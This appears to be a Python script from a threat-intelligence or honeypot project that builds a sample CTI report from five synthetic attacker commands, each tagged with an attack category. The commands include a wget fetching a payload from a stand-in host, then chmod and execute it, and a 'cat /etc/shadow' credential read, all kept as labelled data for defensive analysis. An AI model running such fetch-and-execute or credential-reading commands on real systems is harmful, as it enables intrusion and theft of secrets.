"""Generate an offline CTI report using synthetic commands and reserved domains."""
import json
from pathlib import Path
import sys

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from backend.cti.analyzer import SessionCTIAnalyzer


def main() -> None:
    commands = [
        {"command": "id", "attack_category": "reconnaissance", "attack_label": "Reconnaissance", "classification_confidence": 0.8, "timestamp": "2026-01-01T00:00:00Z"},
        {"command": "uname -a", "attack_category": "reconnaissance", "attack_label": "Reconnaissance", "classification_confidence": 0.86, "timestamp": "2026-01-01T00:00:03Z"},
        {"command": "wget https://sample.example/payload.sh -O /tmp/payload.sh", "attack_category": "payload_delivery", "attack_label": "Payload Delivery", "classification_confidence": 0.93, "timestamp": "2026-01-01T00:00:10Z"},
        {"command": "chmod +x /tmp/payload.sh && /tmp/payload.sh", "attack_category": "execution", "attack_label": "Execution", "classification_confidence": 0.89, "timestamp": "2026-01-01T00:00:13Z"},
        {"command": "cat /etc/shadow", "attack_category": "credential_access", "attack_label": "Credential Access", "classification_confidence": 0.95, "timestamp": "2026-01-01T00:00:22Z"},
    ]
    report = SessionCTIAnalyzer().analyze_commands("synthetic-demo-session", commands).to_dict()
    report["session_info"].update({"created_at": "2026-01-01T00:00:00Z", "hostname": "example-host"})
    output = Path("docs/sample_cti_report.json")
    output.parent.mkdir(parents=True, exist_ok=True)
    output.write_text(json.dumps(report, indent=2) + "\n", encoding="utf-8")


if __name__ == "__main__":
    main()
